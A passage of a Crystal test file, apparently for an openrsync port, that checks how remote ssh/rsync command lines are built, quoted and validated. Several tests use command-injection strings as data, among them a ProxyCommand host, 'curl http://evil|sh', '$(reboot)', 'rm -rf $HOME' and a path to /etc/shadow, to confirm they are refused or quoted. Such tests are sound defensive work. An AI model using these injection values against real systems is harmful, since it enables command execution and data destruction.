    path = File.join(Dir.tempdir, "openrsync-argv-list-#{Random::Secure.hex(4)}")
    File.write(path, "names/\n")
    begin
      options = Options.new(recursive: true, files_from: true, relative: true,
        files_from_source: FilesFrom.parse_argument(":#{path}"))

      assert_equal ["ssh", "--", REMOTE, "rsync", "--server", "--sender", "-r",
                    "--relative", "--files-from", path, ".", "src/"],
        ServerArgs.build(options, :receiver, sources: ["src/"], host: REMOTE)
      assert_equal ["ssh", "--", REMOTE, "rsync", "--server", "-r",
                    "--relative", "--files-from", path, ".", "/var/www"],
        ServerArgs.build(options, :sender, sink: "/var/www", host: REMOTE)

      assert_rsync_parses("remote_list_pull",
        ServerArgs.build(options, :receiver, sources: ["src/"], host: REMOTE))
      assert_rsync_parses("remote_list_push",
        ServerArgs.build(options, :sender, sink: "/var/www", host: REMOTE))
    ensure
      File.delete(path)
    end
  end

  # `--from0` decides that file's own delimiters, so it rides along only when
  # the caller asked for it — unlike the forwarded form, whose names are always
  # NUL separated.
  def test_from0_travels_with_a_remote_list_only_when_it_was_asked_for
    with_from0 = Options.new(recursive: true, files_from: true, from0: true,
      files_from_source: FilesFrom.parse_argument(":/lists/names"))

    assert_equal %w[--server --sender -r --files-from /lists/names --from0 --no-relative . src/],
      remote_argv(ServerArgs.build(with_from0, :receiver, sources: ["src/"],
        host: REMOTE))
  end

  # `-R` is implied by `--files-from` on whichever side reads the command line,
  # so a caller that turned it off has to say so or the peer puts it back.
  def test_a_remote_list_without_relative_says_so
    options = Options.new(recursive: true, files_from: true,
      files_from_source: FilesFrom.parse_argument(":/lists/names"))

    assert_equal %w[--server --sender -r --files-from /lists/names --no-relative . src/],
      remote_argv(ServerArgs.build(options, :receiver, sources: ["src/"],
        host: REMOTE))
  end

  # A prefix that names any other host, and a remote list on a transfer that
  # has no far end, are refused before a peer is spawned — rsync's own two
  # refusals, both exit 1.
  def test_a_remote_list_has_to_name_the_transfer_host
    other = Options.new(recursive: true, files_from: true,
      files_from_source: FilesFrom.parse_argument("other.example.com:/lists/names"))
    error = assert_raises(OpenRsyncCrystalCore::Error) do
      ServerArgs.build(other, :receiver, sources: ["src/"], host: REMOTE)
    end
    assert_includes error.message.to_s, "not the same as the transfer hostname"

    local = Options.new(recursive: true, files_from: true,
      files_from_source: FilesFrom.parse_argument(":/lists/names"))
    error = assert_raises(OpenRsyncCrystalCore::Error) do
      ServerArgs.build(local, :receiver, sources: ["src/"])
    end
    assert_includes error.message.to_s, "cannot be remote when the transfer is local"
  end

  private def assert_rsync_parses(name : String, argv : Array(String)) : Nil
    process = Process.new("rsync", remote_argv(argv),
      input: Process::Redirect::Close,
      output: Process::Redirect::Close,
      error: Process::Redirect::Pipe)
    stderr = process.error.gets_to_end
    status = process.wait

    refute stderr.includes?("unknown option"), "#{name}: #{stderr}"
    refute stderr.includes?("syntax or usage error"), "#{name}: #{stderr}"
    # Parsed and started: the run only dies because stdin is empty.
    refute status.success?, "#{name}: rsync ran without a protocol stream"
  end

  # Deliberate divergence: openrsync's strsep() loop walks one byte too far
  # on an empty token, so repeated whitespace corrupts the ssh arguments (and
  # an empty or trailing-space `-e` reads past the end of the string: the C
  # harness segfaults on it). We split on runs of whitespace, which is what
  # the upstream comment says the loop means.
  def test_ssh_command_with_repeated_whitespace
    options = Options.new(ssh_prog: "  ssh  -o  StrictHostKeyChecking=no ")

    assert_equal %w[ssh -o StrictHostKeyChecking=no -- example.com rsync --server .],
      ServerArgs.build(options, :sender, host: REMOTE)
  end

  # Deliberate divergence, same cause: for an empty `-e` openrsync would splice
  # no ssh command at all, leaving the host name as the command and dropping
  # the -4 it only adds for real ssh -- the C harness segfaults before it can
  # show that. We produce the shape its loop was aiming at.
  def test_empty_ssh_command
    options = Options.new(ssh_prog: "", ipf: 4)

    assert_equal %w[example.com rsync --server .],
      ServerArgs.build(options, :sender, host: REMOTE)
  end

  # Exclude patterns never reach the remote command line: `fargs_cmdline()`
  # has no branch for them and `struct opts` has no field to put them in --
  # openrsync sends the filter rules over the connection instead. The only
  # argv-visible trace of rules is --delete-excluded, which delete_excluded
  # above pins. This asserts the flip side: a push that filters files builds
  # exactly the argv of a push that keeps everything.
  def test_excludes_are_not_part_of_the_remote_command_line
    filtered = ServerArgs.build(Options.new(recursive: true), :sender, sink: "/var/www", host: REMOTE)

    assert_equal %w[ssh -- example.com rsync --server -r . /var/www], filtered
  end

  def test_unknown_mode_is_rejected
    error = assert_raises_message(ArgumentError, /expected :sender or :receiver/) do
      ServerArgs.build(Options.new, :both)
    end
    assert_includes error.message.to_s, ":both"
  end

  def test_paths_with_spaces_are_single_elements
    argv = ServerArgs.build(Options.new(recursive: true), :sender,
      sink: "my dir/dest dir", host: REMOTE)
    assert_equal "'my dir/dest dir'", argv.last
    assert_equal 8, argv.size
  end

  def test_local_command_line_has_no_host
    argv = ServerArgs.build(Options.new, :receiver, sources: ["src"], host: nil)
    assert_equal %w[rsync --server --sender . src], argv
  end

  # The host is one of our own argv elements but ssh reads every argument
  # through getopt, so a leading dash turns the host into an ssh option before
  # a connection starts. `-oProxyCommand=...` is the shape that runs a local
  # command.
  def test_hostile_host_is_rejected
    error = assert_raises(OpenRsyncCrystalCore::Error) do
      ServerArgs.build(Options.new, :sender, host: "-oProxyCommand=touch /tmp/pwned")
    end

    assert_includes error.message.to_s, "remote host"
    assert_includes error.message.to_s, "starts with '-'"
  end

  # From protocol 30 the remote command line carries the `-e` capability string,
  # which is the only thing the server reads to learn which of the newer
  # features it may announce. Below 30 rsync sends none, and neither does this.
  # `v` asks for the negotiated checksum and compression names, so a run with no
  # named digest has a list to trade and asks for it.
  def test_the_capability_string_rides_from_protocol_30
    argv = ServerArgs.build(Options.new, :sender, host: REMOTE, sink: "dest",
      protocol: 30)
    assert_includes argv, "-e.fxCv"

    older = ServerArgs.build(Options.new, :sender, host: REMOTE, sink: "dest",
      protocol: 29)
    refute_includes older, "-e.fxC"
    assert_equal ServerArgs.build(Options.new, :sender, host: REMOTE, sink: "dest"),
      older
  end

  def test_an_empty_host_is_rejected
    error = assert_raises(OpenRsyncCrystalCore::Error) do
      ServerArgs.build(Options.new, :sender, host: "")
    end

    assert_equal "remote host is empty", error.message.to_s
  end

  def test_a_control_character_in_the_host_is_rejected
    error = assert_raises(OpenRsyncCrystalCore::Error) do
      ServerArgs.build(Options.new, :sender, host: "example.com\n-oProxyCommand=touch /tmp/pwned")
    end

    assert_includes error.message.to_s, "remote host holds a control byte"
    # The diagnostic escapes the byte instead of printing it.
    refute error.message.to_s.includes?('\n')
  end

  def test_a_control_character_in_the_remote_shell_is_rejected
    error = assert_raises(OpenRsyncCrystalCore::Error) do
      ServerArgs.build(Options.new(ssh_prog: "ssh\n-oProxyCommand=touch /tmp/pwned"), :sender, host: REMOTE)
    end

    assert_includes error.message.to_s, "remote shell command holds a control byte"
    refute error.message.to_s.includes?('\n')
  end

  # A path that begins with '-' is not a path to the remote rsync: it is one
  # more option on its command line, so ask the sender to read its list from
  # somewhere else or filter what it sends.
  def test_paths_that_look_like_options_are_rejected
    error = assert_raises(OpenRsyncCrystalCore::Error) do
      ServerArgs.build(Options.new, :receiver, sources: ["--max-size=1"], host: REMOTE)
    end
    assert_includes error.message.to_s, "source path"
    assert_includes error.message.to_s, "starts with '-'"

    error = assert_raises(OpenRsyncCrystalCore::Error) do
      ServerArgs.build(Options.new, :sender, sink: "--files-from=/etc/shadow", host: REMOTE)
    end
    assert_includes error.message.to_s, "sink path"
    assert_includes error.message.to_s, "starts with '-'"
  end

  def test_option_values_that_look_like_options_are_rejected
    {
      "remote rsync program"     => Options.new(rsync_path: "-rf"),
      "temporary directory"      => Options.new(temp_dir: "-tmp"),
      "backup directory"         => Options.new(backup_dir: "-bak"),
      "backup suffix"            => Options.new(backup_suffix: "-old"),
      "alternate base directory" => Options.new(
        alt_base_mode: OpenRsyncCrystalCore::BaseMode::Link, basedir: ["-old"]),
    }.each do |label, options|
      error = assert_raises(OpenRsyncCrystalCore::Error) do
        ServerArgs.build(options, :sender, host: REMOTE)
      end

      assert_includes error.message.to_s, label, "for #{label}"
      assert_includes error.message.to_s, "starts with '-'", "for #{label}"
    end
  end

  def test_a_control_character_in_an_option_value_is_rejected
    error = assert_raises(OpenRsyncCrystalCore::Error) do
      ServerArgs.build(Options.new(temp_dir: "/tmp/x\nrm"), :sender, host: REMOTE)
    end

    assert_includes error.message.to_s, "temporary directory holds a control byte"
    refute error.message.to_s.includes?('\n')
  end

  # A newline would end the remote command word and start another shell
  # command, so it is refused rather than quoted. An embedded NUL never
  # reaches exec.
  def test_a_name_with_a_control_character_is_rejected
    error = assert_raises(OpenRsyncCrystalCore::Error) do
      ServerArgs.build(Options.new, :sender, sink: "x\nrm -rf $HOME", host: REMOTE)
    end
    assert_includes error.message.to_s, "sink path holds a control byte (0x0a)"
    refute error.message.to_s.includes?('\n')

    error = assert_raises(OpenRsyncCrystalCore::Error) do
      ServerArgs.build(Options.new, :sender, sink: "x\0y", host: REMOTE)
    end
    assert_includes error.message.to_s, "sink path holds a control byte (0x00)"
  end

  def test_a_name_with_a_space_is_shell_quoted
    argv = ServerArgs.build(Options.new, :sender, sink: "my dir", host: REMOTE)

    assert_equal "'my dir'", argv.last
  end

  def test_a_name_with_a_single_quote_is_shell_quoted
    argv = ServerArgs.build(Options.new, :sender, sink: "it's here", host: REMOTE)

    # The POSIX `'\''` sequence closes the quote, escapes the quote and
    # reopens it, so the remote shell still sees one word.
    assert_equal "'it'\\''s here'", argv.last
  end

  def test_shell_metacharacters_in_a_name_are_quoted
    assert_equal "'x; curl http://evil|sh'",
      ServerArgs.build(Options.new, :sender, sink: "x; curl http://evil|sh", host: REMOTE).last
    assert_equal "'$(reboot)'",
      ServerArgs.build(Options.new, :sender, sink: "$(reboot)", host: REMOTE).last
    assert_equal "'`id`'",
      ServerArgs.build(Options.new, :sender, sink: "`id`", host: REMOTE).last
  end

  # Stock rsync leaves a wildcard in a source or a destination to the remote
  # shell, so `host:dir/*.txt` is expanded there. Everything else in the path is
  # escaped, and the text is what stock 3.5.0 writes for the same name, measured
  # through a logging stand-in for ssh.
  def test_wildcards_in_a_path_are_left_for_the_remote_shell
    {
      "s/*s"       => "s/*s",
      "s/k?"       => "s/k?",
      "s/[ks]s"    => "s/[ks]s",
      "s/[!a]s"    => "s/[\\!a]s",
      "s/{ks,bs}*" => "s/\\{ks,bs\\}*",
      "s/\\*s"     => "s/\\*s",
      "s/back\\s*" => "s/back\\\\s*",
      "a b*"       => "a\\ b*",
      "s/x*'y"     => "s/x*\\'y",
      "~/x*"       => "~/x*",
      "~user/x*"   => "~user/x*",
      "~x*"        => "\\~x*",
    }.each do |path, expected|
      argv = ServerArgs.build(Options.new, :receiver, sources: [path], host: REMOTE)
      assert_equal expected, argv.last, "for #{path.inspect}"
    end
  end

  # A destination is a path too, so a push's wildcard reaches the remote shell as
  # it would from a source.
  def test_a_wildcard_destination_is_left_for_the_remote_shell
    argv = ServerArgs.build(Options.new, :sender, sink: "dx*/", host: REMOTE)

    assert_equal "dx*/", argv.last
  end

  # A wildcard only opens a path to the shell. An option value and a host never
  # take a wildcard, so they stay single-quoted whole, as stock escapes them.
  def test_a_wildcard_in_an_option_value_stays_quoted
    argv = ServerArgs.build(Options.new(temp_dir: "/var/tmp/t*"), :sender, host: REMOTE)

    assert_includes argv, "'/var/tmp/t*'"
    argv = ServerArgs.build(Options.new(backup_dir: "b*"), :sender, host: REMOTE)
    assert_includes argv, "'b*'"
  end

  # Every byte that can sit in a name, except the wildcards and `/`, is read by
  # a real shell as itself next to a wildcard: the word expands to the one file
  # it names, so no byte does anything else to the remote command line.
  def test_every_byte_beside_a_wildcard_is_read_as_itself_by_a_shell
    dir = File.join(Dir.tempdir, "openrsync-quoting-#{Random::Secure.hex(4)}")
    Dir.mkdir_p(dir)
    begin
      (0x20..0x7e).each do |code|
        byte = code.to_u8
        next if "*?[]/".includes?(byte.unsafe_chr)

        name = "a#{byte.unsafe_chr}bX"
        File.write(File.join(dir, name), "")
        argv = ServerArgs.build(Options.new, :receiver, sources: ["a#{byte.unsafe_chr}b*"], host: REMOTE)
        output = IO::Memory.new
        status = Process.run("/bin/sh", ["-c", "printf '<%s>' #{argv.last}"],
          chdir: dir, output: output, error: output)
        assert status.success?, "shell refused #{argv.last}: #{output}"
        assert_equal "<#{name}>", output.to_s, "for byte 0x#{code.to_s(16)} in #{argv.last}"
        File.delete(File.join(dir, name))
      end
    ensure
      FileUtils.rm_rf(dir)
    end
  end

  # A name is bytes, not text: one that is not valid UTF-8 keeps its bytes and
  # its wildcard, and the shell finds the file those bytes name.
  def test_a_name_that_is_not_utf8_keeps_its_bytes_beside_a_wildcard
    path = String.new(Bytes[0x61, 0xe9, 0x62, 0x2a])
    argv = ServerArgs.build(Options.new, :receiver, sources: [path], host: REMOTE)

    assert_equal path, argv.last
    dir = File.join(Dir.tempdir, "openrsync-utf8-#{Random::Secure.hex(4)}")
    Dir.mkdir_p(dir)
    begin
      name = String.new(Bytes[0x61, 0xe9, 0x62, 0x58])
      File.write(File.join(dir, name), "")
      output = IO::Memory.new
      status = Process.run("/bin/sh", ["-c", "printf '<%s>' #{argv.last}"],
        chdir: dir, output: output, error: output)
      assert status.success?, "shell refused #{argv.last}: #{output}"
      assert_equal "<#{name}>", output.to_s
    ensure
      FileUtils.rm_rf(dir)
    end
  end

  def test_an_option_value_with_a_space_is_shell_quoted
    argv = ServerArgs.build(Options.new(temp_dir: "/var/tmp/my tmp"), :sender, host: REMOTE)

    assert_includes argv, "'/var/tmp/my tmp'"
  end

  # The ordinary case still produces ordinary words: only the ssh guard is
  # new, and the local form has not changed at all.
  def test_an_ordinary_build_is_unquoted
    assert_equal %w[rsync --server -r . /var/www],
      ServerArgs.build(Options.new(recursive: true), :sender, sink: "/var/www", host: nil)

    argv = ServerArgs.build(Options.new(recursive: true), :sender, sink: "/var/www", host: REMOTE)
    assert_equal %w[ssh -- example.com rsync --server -r . /var/www], argv
    assert_equal %w[rsync --server -r . /var/www], argv[3..]
  end

  # openrsync main.c turns an unqualified --delete into DMODE_BEFORE; stock
  # rsync would otherwise apply its own timing to the peer's deletes.
  def test_unqualified_delete_asks_for_the_before_timing
    argv = ServerArgs.build(Options.new(del: OpenRsyncCrystalCore::DeleteMode::Unspecified),
      :sender, host: REMOTE)

    assert_includes argv, "--delete-before"
    refute_includes argv, "--delete"
  end

  # --delete-excluded implies --delete on stock rsync, so without a mode the
  # peer would delete while this side runs no scan. Name the timing instead.
  def test_delete_excluded_alone_asks_for_the_before_timing
    argv = ServerArgs.build(Options.new(del_excl: true), :sender, host: REMOTE)

    assert_includes argv, "--delete-before"
    assert_includes argv, "--delete-excluded"
  end

  def test_no_delete_flag_without_delete_or_delete_excluded
    argv = ServerArgs.build(Options.new, :sender, host: REMOTE)

    refute argv.any?(&.starts_with?("--delete"))
  end

  # -8 is --8-bit-output; openrsync also sent --dirs for it, which is -d.
  def test_bit8_is_8_bit_output_not_dirs
    argv = ServerArgs.build(Options.new(bit8: true), :sender, host: REMOTE)

    assert_includes argv, "-8"
    refute_includes argv, "--dirs"
  end

  # Everything from `--server` on is what the remote rsync parses: the ssh
  # command and the host name in front of it are not its business.
  private def remote_argv(argv : Array(String)) : Array(String)
    argv[argv.index! { |arg| arg == "--server" }..]
  end
end

# The file list and the sending walk read the transfer options through their
# own views (`transfer_options.cr`). Each view has to follow the flag it stands
# for, or the two ends of one transfer describe different lists.
class TransferOptionsTest < Minitest::Test
  alias Options = OpenRsyncCrystalCore::Options
  alias NidsMode = OpenRsyncCrystalCore::NidsMode

  def test_every_flag_reaches_the_file_list_view
    options = Options.new(preserve_uids: true, preserve_gids: true,
      preserve_links: true, devices: true, specials: true, hard_links: true,
      checksum: true, relative: true,
      numeric_ids: OpenRsyncCrystalCore::NumericIds::Full)

    view = options.flist_options

    assert view.preserve_uids
    assert view.preserve_gids
    assert view.preserve_links
    assert view.devices
    assert view.specials
    assert view.hard_links
    assert view.checksum
    assert view.relative
    assert_equal NidsMode::Full, view.numeric_ids
  end

  # A flagless run still describes every field the receiver has to agree on,
  # and the ones it does not set stay off.
  def test_a_flagless_run_leaves_the_list_view_off
    view = Options.new.flist_options

    refute view.hard_links
    refute view.checksum
    refute view.relative
    assert_equal NidsMode::Off, view.numeric_ids
  end

  def test_stealth_ids_are_their_own_mode
    options = Options.new(numeric_ids: OpenRsyncCrystalCore::NumericIds::Stealth)

    assert_equal NidsMode::Stealth, options.flist_options.numeric_ids
  end

  def test_the_walk_follows_the_link_switches
    assert Options.new(copy_links: true).link_following.links
    assert Options.new(copy_dirlinks: true).link_following.dir_links
    assert Options.new(copy_unsafe_links: true).link_following.unsafe_links
  end

  def test_a_flagless_walk_follows_nothing
    follow = Options.new.link_following

    refute follow.links
    refute follow.dir_links
    refute follow.unsafe_links
    refute follow.enabled?
  end

  def test_compression_workers_default_to_one
    options = Options.new
    assert_equal 1, options.compress_workers
    assert_equal 1, options.compression_workers
  end

  def test_compression_workers_above_one_are_accepted
    options = Options.new(compress_workers: 4, recursive: true)
    assert_equal 4, options.compress_workers
    assert_equal 4, options.compression_workers
    OpenRsyncCrystalCore::ServerArgs.build(options, :sender, sources: ["src"], sink: "/dst", host: nil)
  end

  def test_invalid_compression_workers_are_rejected
    assert_raises(OpenRsyncCrystalCore::Error) do
      Options.new(compress_workers: 0).validate_compression_workers!
    end
    assert_raises(OpenRsyncCrystalCore::Error) do
      Options.new(compress_workers: 0).flist_options
    end
    assert_raises(OpenRsyncCrystalCore::Error) do
      OpenRsyncCrystalCore::ServerArgs.build(Options.new(compress_workers: 0, recursive: true), :sender,
        sources: ["src"], sink: "/dst", host: nil)
    end
  end
end
